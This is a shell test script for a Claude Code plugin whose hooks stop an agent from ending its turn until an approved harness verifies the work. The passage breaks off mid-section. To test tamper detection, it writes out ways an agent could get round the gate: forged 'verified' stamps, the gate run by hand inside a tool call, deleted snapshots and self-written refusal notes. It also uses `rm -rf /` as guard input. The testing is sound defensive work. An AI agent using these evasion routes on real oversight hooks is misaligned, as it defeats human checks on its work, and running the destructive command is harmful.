python3 "$H" --pre <<<"$p" >/dev/null 2>&1
mkdir -p "$BENDIT_VERIFY_INDEX/denied"; echo u-denied >> "$BENDIT_VERIFY_INDEX/denied/tc1"
pwant tc1 true "tamper control: a quiet call and a bendit-denied one, then nothing new -> let through" 0
chk "... said as nothing changed, not as tampering" "$(said "$EXPECT_STDOUT" | grep -c 'nothing changed since')" 1
# A DENIED CALL RIGHT BEFORE A REFUSAL (ruling T9b1 round 4, R3-2): the record
# lists it as unresolved, so the next "nothing changed" stop cannot trust the
# record -- the gate run by hand during a call whose PostToolUse never fires
# looks exactly like this. It refuses once more (counted), then the call is
# spent: one extra refusal, and the cap still holds.
marks td1 "$PG/src/d1.ts"
p=$(printf '{"session_id":"td1","tool_use_id":"u-denied-before","tool_name":"Bash","tool_input":{"command":"rm -rf /"},"cwd":"%s"}' "$PG")
python3 "$H" --pre <<<"$p" >/dev/null 2>&1
pwant td1 false "denied call, then the first stop: refused (1 of 3)" 2
pwant td1 true  "denied call before the refusal: nothing new, the record is untrusted -> refused once more" 2
chk "... said as a command that never reported back, not as tampering" \
    "$(grep -c 'never reported back' <<<"$EXPECT_STDERR")::$(grep -c 'TAMPERING' <<<"$EXPECT_STDERR")" "1::0"
pwant td1 true  "denied call: the call is spent -> nothing new is let through" 0
chk "... said as nothing changed" "$(said "$EXPECT_STDOUT" | grep -c 'nothing changed since')" 1
pwant td1 false "denied call: a NEW turn refuses as always" 2
pwant td1 true  "denied call: ...and its call stays spent, so nothing new is let through" 0

# R3-2: THE GATE RUN BY HAND INSIDE A CALL WHOSE PostToolUse NEVER FIRES. The
# hand run writes the record, listing its own call as unresolved; the real
# repeat stop used to read "nothing changed" and let the turn end. Now the
# listed call is still unresolved, so the record is not trusted: refused.
for form in procsub runpy; do
  sid="nm-$form"
  marks "$sid" "$PG/src/nm-$form-1.ts"
  pwant "$sid" false "no --mark, $form: the first stop refuses (the real record)" 2
  marks "$sid" "$PG/src/nm-$form-2.ts"
  case "$form" in
    procsub) cmd="PYTHONPATH='$SD' python3 <(cat '$H') <<< '$(forged "$sid")'" ;;
    runpy)   cmd="python3 -c 'import runpy,sys; sys.argv=[sys.argv[1]]; runpy.run_path(sys.argv[0], run_name=\"__main__\")' '$H' <<< '$(forged "$sid")'" ;;
  esac
  before=$(cat "$REC/$sid" 2>/dev/null)
  p=$(python3 -c 'import json,sys; print(json.dumps({"session_id":sys.argv[1],"tool_use_id":sys.argv[2],
"tool_name":"Bash","tool_input":{"command":sys.argv[3]},"cwd":sys.argv[4]}))' "$sid" "u-nm-$form" "$cmd" "$PG")
  python3 "$H" --pre <<<"$p" >/dev/null 2>&1
  ( cd "$PG" && eval "$cmd" ) >/dev/null 2>&1     # ...and its PostToolUse never fires
  chk "no --mark, $form: the forgery really rewrote the record" \
      "$([ "$(cat "$REC/$sid" 2>/dev/null)" != "$before" ] && echo rewritten || echo unchanged)" rewritten
  pwant "$sid" true "no --mark, $form: the real repeat stop REFUSES (the record lists a call still running)" 2
  chk "... and no let-through was recorded" "$(lt_count "$sid")" 0
  # The same call's --mark arriving late: the record was written while it ran.
  python3 "$H" --mark <<<"$p" >/dev/null 2>&1
  pwant "$sid" true "no --mark, $form: when that call does report back, the record it is listed in is TAMPERING" 2
  chk "... said as tampering" "$(grep -c 'TAMPERING' <<<"$EXPECT_STDERR")" 1
done

# R3-3: A SNAPSHOT REMOVED DURING ITS OWN CALL. --pre ran (its start stamp is
# there), so a missing snapshot is not "unchecked": it is tampering.
marks t33 "$PG/src/t33-1.ts"
pwant t33 false "snapshot removed: the first stop refuses" 2
marks t33 "$PG/src/t33-2.ts"
bcall t33 u-del "rm -f '$BENDIT_VERIFY_INDEX/tamper-pre/t33-u-del'; PYTHONPATH='$SD' python3 <(cat '$H') <<< '$(forged t33)'"
pwant t33 true "snapshot removed during its call (and the gate run by hand) -> TAMPERING" 2
chk "... said as tampering" "$(grep -c 'TAMPERING.*removed during it' <<<"$EXPECT_STDERR")" 1
marks t33b "$PG/src/t33b-1.ts"
pwant t33b false "snapshot removed alone: the first stop refuses" 2
bcall t33b u-del2 "rm -f '$BENDIT_VERIFY_INDEX/tamper-pre/t33b-u-del2'"
pwant t33b true "a call that removes only its own snapshot -> TAMPERING (fails closed)" 2
# A listed call whose snapshot vanished before it was spent (removed by a
# LATER call, which its own --mark cannot see): the stop catches it.
marks t33c "$PG/src/t33c-1.ts"
p=$(printf '{"session_id":"t33c","tool_use_id":"u-gone","tool_name":"Bash","tool_input":{"command":"rm -rf /"},"cwd":"%s"}' "$PG")
python3 "$H" --pre <<<"$p" >/dev/null 2>&1
pwant t33c false "listed snapshot removed later: the first stop refuses (it lists the denied call)" 2
bcall t33c u-remover "rm -f '$BENDIT_VERIFY_INDEX/tamper-pre/t33c-u-gone'"
pwant t33c true "listed snapshot removed by a later call -> TAMPERING" 2
chk "... said as tampering" "$(grep -c 'TAMPERING.*the record lists is gone' <<<"$EXPECT_STDERR")" 1
# CONTROLS: a call with no tool_use_id, and a call whose --pre never ran, are
# not checked (documented); neither is taken for tampering.
marks t34 "$PG/src/t34-1.ts"
pwant t34 false "unchecked calls: the first stop refuses" 2
p=$(printf '{"session_id":"t34","tool_name":"Bash","tool_input":{"command":"ls"},"cwd":"%s"}' "$PG")
python3 "$H" --pre <<<"$p" >/dev/null 2>&1; python3 "$H" --mark <<<"$p" >/dev/null 2>&1
p=$(printf '{"session_id":"t34","tool_use_id":"u-nopre","tool_name":"Bash","tool_input":{"command":"ls"},"cwd":"%s"}' "$PG")
python3 "$H" --mark <<<"$p" >/dev/null 2>&1
pwant t34 true "control: no tool_use_id, and no --pre -> not tampering; nothing new is let through" 0

# R3-1: A `verified` STAMP WRITTEN DURING A TOOL CALL IS NEVER PROOF, whatever
# the command's text says. The exemption for commands that mention verify.sh is
# gone (`true # verify.sh` passed it); at the next stop the gate runs the
# approved harness ITSELF instead -- pass: verified, fail: refused.
HRAN="$T/harness-ran"
printf '# the approved harness: counts its runs\necho run >> %s\n' "$HRAN" > "$PG/.claude/verify-harness" 2>/dev/null \
  || { mkdir -p "$PG/.claude"; printf '# the approved harness: counts its runs\necho run >> %s\n' "$HRAN" > "$PG/.claude/verify-harness"; }
trust_harness "$PG"
runs() { if [ -f "$HRAN" ]; then grep -c . "$HRAN"; else echo 0; fi; }
forge_stamp="true # verify.sh
mkdir -p .claude/.bendit-state; touch .claude/.bendit-state/verified"
marks r31 "$PG/src/r31.ts"
bcall r31 u-r31 "$forge_stamp"
rm -f "$HRAN"
pwant r31 false "R3-1: a stamp written by \`true # verify.sh\` is not proof: the gate runs the harness (pass -> verified)" 0
chk "... the harness really ran, once" "$(runs)" 1
chk "... and the person is told the declared harness verified it, not the stamp" \
    "$(said "$EXPECT_STDOUT" | grep -c "verified by pg's declared harness")::$(said "$EXPECT_STDOUT" | grep -c 'verified by /bendit:verify')" "1::0"
printf '# the approved harness, failing\necho run >> %s\nexit 1\n' "$HRAN" > "$PG/.claude/verify-harness"
trust_harness "$PG"
marks r31f "$PG/src/r31f.ts"
bcall r31f u-r31f "$forge_stamp"
rm -f "$HRAN"
pwant r31f false "R3-1: the same forged stamp, the harness FAILS -> refused" 2
chk "... the harness really ran" "$(runs)" 1
chk "... and the refusal says the stamp was not taken as proof" "$(grep -c 'not taken as proof' <<<"$EXPECT_STDERR")" 1
# A python call that writes the stamp: the same (it used to be "tampering", and
# the stamp deleted; now it is simply not proof).
marks r31p "$PG/src/r31p.ts"
bcall r31p u-r31p "python3 -c 'import os; open(os.path.join(\".claude\", \".bendit\" + \"-state\", \"verified\"), \"w\").close()'"
rm -f "$HRAN"
pwant r31p false "R3-1: a stamp written by a python call, the harness fails -> refused" 2
chk "... the harness ran instead of trusting the stamp" "$(runs)" 1
# GENUINE: a real /bendit:verify run (verify.sh runs the declared harness and
# writes the stamp during its call), then the stop: the gate runs the harness
# once more and the turn ends verified.
printf '# the approved harness: counts its runs\necho run >> %s\n' "$HRAN" > "$PG/.claude/verify-harness"
trust_harness "$PG"
marks r31v "$PG/src/r31v.ts"
rm -f "$HRAN"
bcall r31v u-r31v "bash '$SD/verify.sh'"
chk "genuine verify: verify.sh ran the harness and wrote the stamp" \
    "$(runs)::$([ -f "$PG/.claude/.bendit-state/verified" ] && echo stamped)" "1::stamped"
pwant r31v false "genuine verify: the stop re-runs the approved harness and the turn ends verified" 0
chk "... the harness ran once more, at the stop" "$(runs)" 2
# CONTROL: a stamp written OUTSIDE any tool call (the person, in a terminal) is
# trusted as before: the harness is not run.
marks r31c "$PG/src/r31c.ts"
rm -f "$HRAN"
stamp_t="$PG/.claude/.bendit-state/verified"; touch -t 203001011200 "$stamp_t"
pwant r31c false "control: a stamp written outside a tool call -> verified by it, said" 0
chk "... said as the stamp, and the harness was not run" \
    "$(said "$EXPECT_STDOUT" | grep -c 'verified by /bendit:verify at')::$(runs)" "1::0"
rm -f "$PG/.claude/verify-harness" "$HRAN" "$stamp_t"
# No approved harness at all: the stamp still counts for nothing, and the gate
# says why instead of sending the agent back to /bendit:verify in a loop.
marks r31n "$PG/src/r31n.ts"
bcall r31n u-r31n "$forge_stamp"
pwant r31n false "R3-1, no harness: a stamp written during a call -> refused, told what would count" 2
chk "... names the stamp and the harness it would need" \
    "$(grep -c 'written during a tool' <<<"$EXPECT_STDERR")::$(grep -c 'adopt --detailed, which writes one' <<<"$EXPECT_STDERR")" "1::1"
# ...and such a stamp does not "cover" pending marks removed in the same call:
# the removal is still said to the person as done by hand, and counted.
marks r31h "$PG/src/r31h.ts"
bcall r31h u-r31h "$forge_stamp
rm -f .claude/.bendit-state/pending-r31h"
pwant r31h false "R3-1: a stamp written during a call does not cover pending removed by hand" 0
chk "... said as removed by hand, and counted" \
    "$(said "$EXPECT_STDOUT" | grep -c 'removed by hand')::$(lt_count r31h)" "1::1"

echo
echo "  FAILED AND REFUSED CALLS RESOLVE (ruling T9b1 round 5)"
# fcall <sid> <tool_use_id> <command> -- a Bash call that FAILS: --pre, the
# command, then the PostToolUseFailure --mark Claude Code sends for it.
fcall() {
  local p; p=$(python3 -c 'import json,sys; print(json.dumps({"session_id":sys.argv[1],"tool_use_id":sys.argv[2],
"hook_event_name":"PostToolUseFailure","tool_name":"Bash","tool_input":{"command":sys.argv[3]},"cwd":sys.argv[4],
"error":"Exit code 1"}))' "$1" "$2" "$3" "$PG")
  python3 "$H" --pre <<<"$p" >/dev/null 2>&1
  ( cd "$PG" && eval "$3" ) >/dev/null 2>&1
  python3 "$H" --mark <<<"$p" >/dev/null 2>&1
}
fstop() { printf '{"session_id":"%s","cwd":"%s","stop_hook_active":true}' "$1" "$PG"; }
# The hook itself: Claude Code sends PostToolUseFailure, not PostToolUse, for a
# started tool that failed, so hooks.json must run --mark there too.
chk "hooks.json runs --mark on PostToolUseFailure, for the same tools as PostToolUse" "$(python3 -c '
import json, sys
h = json.load(open(sys.argv[1]))["hooks"]
def m(ev): return sorted(g.get("matcher", "") for g in h.get(ev, []) for x in g["hooks"] if " require-verification.py --mark;;" in x["command"])
print("same" if m("PostToolUseFailure") and m("PostToolUseFailure") == m("PostToolUse") else "differs")' "$SD/../hooks/hooks.json")" same
# (a) `...; false`: the call fails, so PostToolUse never fires -- but
# PostToolUseFailure does, and resolves it. The gate run by hand TWICE inside
# it (the round-4 gap) is then reported as tampering.
marks ff1 "$PG/src/ff1-1.ts"
pwant ff1 false "failed call: the first stop refuses" 2
marks ff1 "$PG/src/ff1-2.ts"
fcall ff1 u-ff1 "PYTHONPATH='$SD' python3 <(cat '$H') <<< '$(fstop ff1)'; PYTHONPATH='$SD' python3 <(cat '$H') <<< '$(fstop ff1)'; false"
pwant ff1 true "a call ending in \`false\` with the gate run by hand twice -> TAMPERING (its failure hook resolved it)" 2
chk "... said as tampering" "$(grep -c 'TAMPERING' <<<"$EXPECT_STDERR")" 1
chk "... and no let-through was recorded" "$(lt_count ff1)" 0
chk "... and the call's snapshot is resolved" \
    "$([ -e "$BENDIT_VERIFY_INDEX/tamper-pre/ff1-u-ff1" ] && echo left || echo resolved)" resolved
# CONTROL: an ordinary failing command is no tampering and costs nothing.
marks ff2 "$PG/src/ff2.ts"
pwant ff2 false "control, failed call: the first stop refuses" 2
fcall ff2 u-ff2 "ls src >/dev/null; false"
pwant ff2 true "control: a plain failing command, nothing new -> let through, no extra refusal" 0
chk "... said as nothing changed" "$(said "$EXPECT_STDOUT" | grep -c 'nothing changed since')" 1
# A failed Edit wrote nothing: its failure hook marks nothing.
printf '{"session_id":"ff3","hook_event_name":"PostToolUseFailure","tool_name":"Edit","tool_use_id":"u-ff3","tool_input":{"file_path":"%s"},"error":"old_string not found"}' \
  "$PG/src/ff3.ts" | python3 "$H" --mark >/dev/null 2>&1
pwant ff3 false "a failed Edit marks nothing -> the stop is allowed" 0

# (b) A call a BENDIT guard refused never runs: the guard notes its id, and the
# gate treats it as resolved without running -- no extra refusal.
marks bd1 "$PG/src/bd1.ts"
p=$(printf '{"session_id":"bd1","tool_use_id":"u-bd1","tool_name":"Bash","tool_input":{"command":"rm -rf /"},"cwd":"%s"}' "$PG")
python3 "$H" --pre <<<"$p" >/dev/null 2>&1
chk "bendit-refused call: block-dangerous-bash really refuses it" \
    "$(python3 "$SD/block-dangerous-bash.py" <<<"$p" >/dev/null 2>&1; echo $?)" 2
chk "... and notes its id for the gate" "$(grep -c '^u-bd1$' "$BENDIT_VERIFY_INDEX/denied/bd1" 2>/dev/null || echo 0)" 1
pwant bd1 false "bendit-refused call, then the first stop: refused" 2
pwant bd1 true  "bendit-refused call before the refusal: nothing new -> let through, NO extra refusal" 0
chk "... said as nothing changed" "$(said "$EXPECT_STDOUT" | grep -c 'nothing changed since')" 1
chk "... and its snapshot is resolved without running" \
    "$([ -e "$BENDIT_VERIFY_INDEX/tamper-pre/bd1-u-bd1" ] && echo left || echo resolved)" resolved
# The other two denying Bash guards note the id too.
LSR="$T/lsr"; mkdir -p "$LSR"; git -C "$LSR" init -q
python3 "$SD/features.py" set "$LSR" ls-guard on "ls is a formatter" >/dev/null 2>&1
p=$(printf '{"session_id":"bd2","tool_use_id":"u-bd2","tool_name":"Bash","tool_input":{"command":"ls | wc -l"},"cwd":"%s"}' "$LSR")
chk "block-ls-parsing refuses and notes the id" \
    "$(python3 "$SD/block-ls-parsing.py" <<<"$p" >/dev/null 2>&1; echo $?)::$(grep -c '^u-bd2$' "$BENDIT_VERIFY_INDEX/denied/bd2" 2>/dev/null || echo 0)" "2::1"
p=$(printf '{"session_id":"bd3","tool_use_id":"u-bd3","tool_name":"Bash","tool_input":{"command":"v=\\"a b\\"; for x in $v; do echo $x; done"},"cwd":"%s"}' "$PG")
# The zsh guard acts only when $SHELL names zsh (it reads the name, not a binary);
# set it here so the case does not depend on the runner's shell (Linux CI: bash).
chk "block-zsh-wordsplit refuses and notes the id" \
    "$(SHELL=/bin/zsh python3 "$SD/block-zsh-wordsplit.py" <<<"$p" >/dev/null 2>&1; echo $?)::$(grep -c '^u-bd3$' "$BENDIT_VERIFY_INDEX/denied/bd3" 2>/dev/null || echo 0)" "2::1"
# A FORGED refusal note: the call writes one for ITSELF (the guard run by hand)
# and runs the gate by hand; the call then reports back -> tampering.
marks bd4 "$PG/src/bd4-1.ts"
pwant bd4 false "forged refusal note: the first stop refuses" 2
marks bd4 "$PG/src/bd4-2.ts"
self=$(printf '{"session_id":"bd4","tool_use_id":"u-bd4","tool_name":"Bash","tool_input":{"command":"rm -rf /"},"cwd":"%s"}' "$PG")
bcall bd4 u-bd4 "python3 '$SD/block-dangerous-bash.py' <<< '$self'; PYTHONPATH='$SD' python3 <(cat '$H') <<< '$(fstop bd4)'"
chk "... the forged note was really written" "$(grep -c '^u-bd4$' "$BENDIT_VERIFY_INDEX/denied/bd4" 2>/dev/null || echo 0)" 1
pwant bd4 true "a call that notes itself as refused and then reports back -> TAMPERING" 2
chk "... said as tampering" "$(grep -c 'TAMPERING' <<<"$EXPECT_STDERR")" 1
# (c) A call denied by ANOTHER plugin's hook fires nothing bendit sees: it still
# costs one extra refusal (pinned above: "denied call before the refusal").

# (d) R4-1: A REPO WITH A verify-* SKILL AND NO APPROVED HARNESS. The first stop
# must not send the agent to /bendit:verify, whose stamp can never end the turn.
SKR="$T/skr"; mkdir -p "$SKR/src" "$SKR/.claude/skills/verify-app/bin"; git -C "$SKR" init -q
marks sk1 "$SKR/src/a.ts"
stopc sk1 "$SKR" "skill repo, no approved harness: the first stop points at a harness the gate can run" >/dev/null
chk "skill repo, no harness: the first stop refuses" "$EXPECT_CODE" 2
chk "... it names .claude/verify-harness and adopt --detailed, and not 'Run /bendit:verify'" \
    "$(grep -c 'verify-harness (one shell' <<<"$EXPECT_STDERR")::$(grep -c 'adopt --detailed' <<<"$EXPECT_STDERR")::$(grep -c 'Run /bendit:verify' <<<"$EXPECT_STDERR")" "1::1::0"
rm -rf "$SKR"
rm -rf "$PG"

echo
echo "  RED EVIDENCE -- a new test that changed with production code must have been seen failing (9f)"
# What counts: a TEST FILE by its name (test_*.py, *_test.py|go|rb, *_spec.rb,
# *.test.* / *.spec.*, *Test.java and the like, or anything under __tests__/);
# PRODUCTION CODE is a marked file with a source extension that is not a test
# and not under a test or fixture folder. NEW means not in HEAD. A failing run
# is recorded by --mark from PostToolUseFailure, for ONE command that names the
# test file, in the session index (red/<session>), and only for a call whose
# --pre snapshot it resolves.
RR="$T/red"; mkdir -p "$RR/src" "$RR/tests"
git -C "$RR" init -q
git -C "$RR" config user.email t@example.com; git -C "$RR" config user.name t
printf 'def add(a, b):\n    return a + b\n' > "$RR/src/calc.py"
printf 'import sys\nsys.exit(0)\n' > "$RR/tests/test_old.py"
git -C "$RR" add -A >/dev/null 2>&1
GIT_AUTHOR_DATE=2026-01-01T00:00:00 GIT_COMMITTER_DATE=2026-01-01T00:00:00 \
  git -C "$RR" commit -qm init >/dev/null 2>&1
mkdir -p "$RR/.claude"; printf 'true\n' > "$RR/.claude/verify-harness"; trust_harness "$RR"
RED="$BENDIT_VERIFY_INDEX/red"
# rcall <sid> <tool_use_id> <event> <command> [extra json] -- one Bash call, run
# for real in $RR between --pre and the event Claude Code sends after it. A
# failure's `error` holds "Exit code 1" and EVERY runner's own failure text
# ($SIG), so a case that is not RED is refused by the rule it tests.
SIG='FAILED (failures=1)\n=== 1 failed in 0.01s ===\n--- FAIL: TestAdd (0.00s)\nnot ok 1 adds\n# fail 1\ntest result: FAILED. 0 passed; 1 failed'
rcall() {
  local p; p=$(python3 -c 'import json,sys
d = {"session_id": sys.argv[1], "tool_use_id": sys.argv[2], "hook_event_name": sys.argv[3],
     "tool_name": "Bash", "tool_input": {"command": sys.argv[4]}, "cwd": sys.argv[5]}
if sys.argv[3] == "PostToolUseFailure": d["error"] = "Exit code 1\n" + sys.argv[7].replace("\\n", "\n")
d.update(json.loads(sys.argv[6]) if len(sys.argv) > 6 and sys.argv[6] else {})
print(json.dumps(d))' "$1" "$2" "$3" "$4" "$RR" "${5:-}" "$SIG")
  python3 "$H" --pre <<<"$p" >/dev/null 2>&1
  ( cd "$RR" && eval "$4" ) >/dev/null 2>&1
  python3 "$H" --mark <<<"$p" >/dev/null 2>&1
}
# rrun <sid> <tool_use_id> <command> -- the same, but the event and the exit
# code are the command's REAL result (exit 0: PostToolUse; else
# PostToolUseFailure with "Exit code N" and the command's real output), the
# way Claude Code's docs say it reports it.
rrun() {
  local base rc p
  base=$(python3 -c 'import json,sys
print(json.dumps({"session_id": sys.argv[1], "tool_use_id": sys.argv[2], "tool_name": "Bash",
                  "tool_input": {"command": sys.argv[3]}, "cwd": sys.argv[4]}))' "$1" "$2" "$3" "$RR")
  python3 "$H" --pre <<<"$base" >/dev/null 2>&1
  ( cd "$RR" && eval "$3" ) >"$RR/.out" 2>&1; rc=$?
  p=$(python3 -c 'import json,sys
d = json.loads(sys.argv[1]); rc = int(sys.argv[2])
d["hook_event_name"] = "PostToolUse" if rc == 0 else "PostToolUseFailure"
if rc: d["error"] = "Exit code %d\n%s" % (rc, open(sys.argv[3], errors="replace").read())
print(json.dumps(d))' "$base" "$rc" "$RR/.out")
  rm -f "$RR/.out"
  python3 "$H" --mark <<<"$p" >/dev/null 2>&1
  RRC=$rc
}
# redit <sid> <rel> <content> -- an Edit/Write the way the engine marks it.
redit() { mkdir -p "$(dirname "$RR/$2")"; printf '%s' "$3" > "$RR/$2"
  printf '{"session_id":"%s","tool_name":"Write","tool_input":{"file_path":"%s"}}' "$1" "$RR/$2" | python3 "$H" --mark >/dev/null 2>&1; }
rstop() { expect_capture "$3" python3 "$H" \
            <<<"$(printf '{"session_id":"%s","cwd":"%s","stop_hook_active":%s}' "$1" "$RR" "$2")" >/dev/null; }
rwant() { rstop "$1" false "$2"; chk "$2" "$EXPECT_CODE" "$3"; }
rhas() { case "$EXPECT_STDERR$EXPECT_STDOUT" in *"$2"*) chk "$1" ok ok ;; *) chk "$1" "$EXPECT_STDERR" "contains: $2" ;; esac; }
reset_rr() { git -C "$RR" checkout -q -- . 2>/dev/null; git -C "$RR" clean -qfd -e .claude 2>/dev/null; }
FAILING='import sys
sys.exit(1)
'
PASSING='import sys
sys.exit(0)
'
# The recogniser, judged on paths alone.
chk "which paths are tests, and which production code" "$(python3 -c '
import importlib.util, sys
s = importlib.util.spec_from_file_location("rv", sys.argv[1]); m = importlib.util.module_from_spec(s)
s.loader.exec_module(m)
for p in ["tests/test_calc.py", "src/calc_test.py", "pkg/x_test.go", "spec/a_spec.rb", "web/a.test.ts",
          "web/a.spec.tsx", "scripts/x.test.sh", "src/FooTest.java", "src/__tests__/a.ts",
          "src/calc.py", "src/latest.py", "src/contest.py", "src/attest_x.py", "src/Latest.java",
          "tests/helpers.py", "tests/fixtures/x.ts", "tests/conftest.py", "package.json", "src/x.css"]:
    print(p, "test" if m.is_test_file(p) else "prod" if m.is_production(p) else "-")
' "$H" | tr '\n' ';')" "tests/test_calc.py test;src/calc_test.py test;pkg/x_test.go test;spec/a_spec.rb test;web/a.test.ts test;web/a.spec.tsx test;scripts/x.test.sh test;src/FooTest.java test;src/__tests__/a.ts test;src/calc.py prod;src/latest.py prod;src/contest.py prod;src/attest_x.py prod;src/Latest.java prod;tests/helpers.py -;tests/fixtures/x.ts -;tests/conftest.py -;package.json -;src/x.css prod;"

# A stand-in pytest (it prints pytest's failure summary and exits 1), on
# PYTHONPATH for this section, so a `python3 -m pytest` run is the same on
# every machine, pytest installed or not.
FAKEPY="$T/fakepy"; mkdir -p "$FAKEPY"
printf 'import sys\nprint("=== 1 failed in 0.01s ===")\nsys.exit(1)\n' > "$FAKEPY/pytest.py"
export PYTHONPATH="$FAKEPY"
# What counts as a RUN OF A TEST RUNNER, and its "tests failed" exit code.
chk "which commands are a recognised test runner (and the code that means tests failed)" "$(python3 -c '
import importlib.util, shlex, sys
s = importlib.util.spec_from_file_location("rv", sys.argv[1]); m = importlib.util.module_from_spec(s)
s.loader.exec_module(m)
for c in ["pytest t.py", "python3 -m pytest t.py", "python3.11 -m unittest t.py", "uv run pytest t.py",
          "npx vitest run a.test.ts", "pnpm exec jest a.test.ts", "yarn jest a.test.ts", "node --test a.test.js",
          "bun test a.test.ts", "deno test a.test.ts", "go test ./pkg", "cargo test --test api", "bats x.bats",
          "bundle exec rspec a_spec.rb", "bash x.test.sh",
          "python3 t.py", "python3 -c pass t.py", "python3 -m nosuchmodule_xyz t.py", "bash -c true x.test.sh",
          "sh -c false x.test.sh", "node -e 1 --test a.test.js", "pytest -p evil t.py", "pytest -c x.ini t.py",
          "pytest -xc x.ini t.py", "go test -exec false ./pkg", "go vet ./pkg", "npm test", "mocha a.test.js",
          "bash x.test.sh extra", "go test -exec=false ./pkg", "go test --exec=false ./pkg",
          "npx jest --config=x.js a.test.ts", "npx jest -c x.js a.test.ts", "npx jest --globalSetup=./g.js a.test.ts",
          "npx vitest run --setupFiles=./s.js a.test.ts", "npx vitest run -t nomatch a.test.ts",
          "npx jest --testNamePattern=nomatch a.test.ts", "pytest -p=evil t.py", "pytest --rootdir=/x t.py",
          "pytest --pyargs=x t.py", "node --require=./x.js --test a.test.js"]:
    r = m._runner(shlex.split(c))
    print(c, "->", "%s:%d" % (r[0], m.RUNNERS[r[0]][0]) if r else "-")
' "$H" | tr '\n' ';')" "pytest t.py -> pytest:1;python3 -m pytest t.py -> pytest:1;python3.11 -m unittest t.py -> unittest:1;uv run pytest t.py -> pytest:1;npx vitest run a.test.ts -> vitest:1;pnpm exec jest a.test.ts -> jest:1;yarn jest a.test.ts -> jest:1;node --test a.test.js -> node --test:1;bun test a.test.ts -> bun test:1;deno test a.test.ts -> deno test:1;go test ./pkg -> go test:1;cargo test --test api -> cargo test:101;bats x.bats -> bats:1;bundle exec rspec a_spec.rb -> rspec:1;bash x.test.sh -> shell:1;python3 t.py -> -;python3 -c pass t.py -> -;python3 -m nosuchmodule_xyz t.py -> -;bash -c true x.test.sh -> -;sh -c false x.test.sh -> -;node -e 1 --test a.test.js -> -;pytest -p evil t.py -> -;pytest -c x.ini t.py -> -;pytest -xc x.ini t.py -> -;go test -exec false ./pkg -> -;go vet ./pkg -> -;npm test -> -;mocha a.test.js -> -;bash x.test.sh extra -> -;go test -exec=false ./pkg -> -;go test --exec=false ./pkg -> -;npx jest --config=x.js a.test.ts -> -;npx jest -c x.js a.test.ts -> -;npx jest --globalSetup=./g.js a.test.ts -> -;npx vitest run --setupFiles=./s.js a.test.ts -> -;npx vitest run -t nomatch a.test.ts -> -;npx jest --testNamePattern=nomatch a.test.ts -> -;pytest -p=evil t.py -> -;pytest --rootdir=/x t.py -> -;pytest --pyargs=x t.py -> -;node --require=./x.js --test a.test.js -> -;"

# r1: production code AND a new test, never seen failing -> refused, though the
# harness passes; the turn says which test and what to do. Then the REAL flow,
# with a real runner (python3 -m unittest): the test fails while the production
# change is set aside -> RED recorded; the change is put back and the test
# passes -> verified.
UT='import os, sys, unittest
sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "src"))
import calc


class T(unittest.TestCase):
    def test_mul(self):
        self.assertEqual(calc.mul(2, 3), 6)
'
WITH_MUL='def add(a, b):
    return a + b


def mul(a, b):
    return a * b
'
WITHOUT_MUL='def add(a, b):
    return a + b
'
redit r1 src/calc.py "$WITH_MUL"
redit r1 tests/test_calc.py "$UT"
rwant r1 "RED: production code and a NEW test, never seen failing -> refused, harness passing or not" 2
rhas "... it names the test" "tests/test_calc.py"
rhas "... and says bendit never saw it fail" "never saw it fail"
rhas "... and how a failing run is recorded" "command whose one target is that file"
chk "... and the change is still pending" "$([ -s "$RR/.claude/.bendit-state/pending-r1" ] && echo pending || echo cleared)" pending
# The agent sets the production change aside and runs the new test for real.
redit r1 src/calc.py "$WITHOUT_MUL"
rrun r1 u-r1a "python3 -m unittest tests/test_calc.py"
chk "... the real unittest run failed with unittest's own code (1)" "$RRC" 1
chk "... the failing run is recorded in the session index, with the test's hash" \
    "$(awk -F'\t' '$4 == "tests/test_calc.py" && length($5) == 24' "$RED/r1" 2>/dev/null | grep -c .)" 1
redit r1 src/calc.py "$WITH_MUL"
rrun r1 u-r1b "python3 -m unittest tests/test_calc.py"
chk "... and with the change back, the same real run passes" "$RRC" 0
rwant r1 "RED: the same turn, after a failing run of that test -> verified" 0
rhas "... said as verified by the harness" "verified by red's declared harness"

# The same with a REAL pytest, where one is installed (the stand-in is set aside).
if env -u PYTHONPATH python3 -c 'import pytest' 2>/dev/null; then
  reset_rr
  redit r1p src/calc.py "$WITH_MUL"
  redit r1p tests/test_calc.py "$UT"
  redit r1p src/calc.py "$WITHOUT_MUL"
  ( unset PYTHONPATH; rrun r1p u-r1pa "python3 -m pytest tests/test_calc.py" )
  redit r1p src/calc.py "$WITH_MUL"
  rwant r1p "RED: a real failing pytest run, then the change back -> verified" 0
else
  echo "  (skipped: no pytest installed here, so the real-pytest control cannot be run)"
fi

# An edit to the test AFTER its failing run voids the mark: it must fail again.
reset_rr
redit r1h src/calc.py "$WITH_MUL"
redit r1h tests/test_calc.py "$UT"
redit r1h src/calc.py "$WITHOUT_MUL"
rrun r1h u-r1ha "python3 -m unittest tests/test_calc.py"
redit r1h src/calc.py "$WITH_MUL"
redit r1h tests/test_calc.py "$UT
    def test_add(self):
        self.assertEqual(calc.add(2, 3), 5)
"
rwant r1h "RED: the test edited after its failing run -> the mark is void, refused" 2
rhas "... refused for RED" "never saw it fail"
redit r1h src/calc.py "$WITHOUT_MUL"
rrun r1h u-r1hb "python3 -m unittest tests/test_calc.py"
redit r1h src/calc.py "$WITH_MUL"
rwant r1h "RED: ... seen failing again as it is now -> verified" 0

# Controls: the rule applies only to production code AND a new test together.
reset_rr
redit r2 src/calc.py 'def add(a, b):
    return b + a
'
rwant r2 "RED CONTROL: production code only -> verified as before" 0
reset_rr
redit r3 tests/test_new3.py "$PASSING"
rwant r3 "RED CONTROL: a new test only -> verified as before" 0
reset_rr
redit r4 src/calc.py 'def add(a, b):
    return (a + b)
'
redit r4 tests/test_old.py 'import sys
sys.exit(0)  # changed
'
rwant r4 "RED CONTROL: production code and an EXISTING test (in HEAD) -> verified as before" 0
reset_rr
redit r5 src/calc.py 'def add(a, b):
    return a + b  # five
'
redit r5 tests/test_r5.py "$PASSING"
sleep 1; echo "the test pins behaviour that already worked" > "$RR/.claude/.bendit-state/skipped-r5"
rwant r5 "RED: a recorded skip reason still ends the turn" 0
rm -f "$RR/.claude/.bendit-state/skipped-r5"

# What does NOT record a failing run.
reset_rr
redit r6 src/calc.py 'def add(a, b):
    return a + b  # six
'
redit r6 tests/test_r6.py "$PASSING"
redit r6 tests/test_r6b.py "$PASSING"
rcall r6 u-r6a PostToolUseFailure "python3 -m pytest tests/test_r6.py; false"
